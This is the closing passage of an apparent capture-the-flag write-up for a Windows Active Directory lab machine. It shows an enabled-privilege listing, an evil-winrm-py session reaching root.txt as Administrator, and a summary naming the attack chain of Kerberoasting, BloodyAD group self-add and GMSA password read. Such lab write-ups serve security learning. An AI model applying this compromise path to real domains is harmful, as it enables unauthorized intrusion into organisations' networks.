SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

- We have Administrator rights

# Root.txt

```
evil-winrm-py PS C:\Users\Administrator\Desktop> dir

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       11/14/2025   5:56 PM             34 root.txt
```

Summary:

-

Starting henry credentials, web/LDAP/SMB enumeration, Kerberoasting, BloodyAD add-self and GMSA read, then root.txt and PWNED!!.
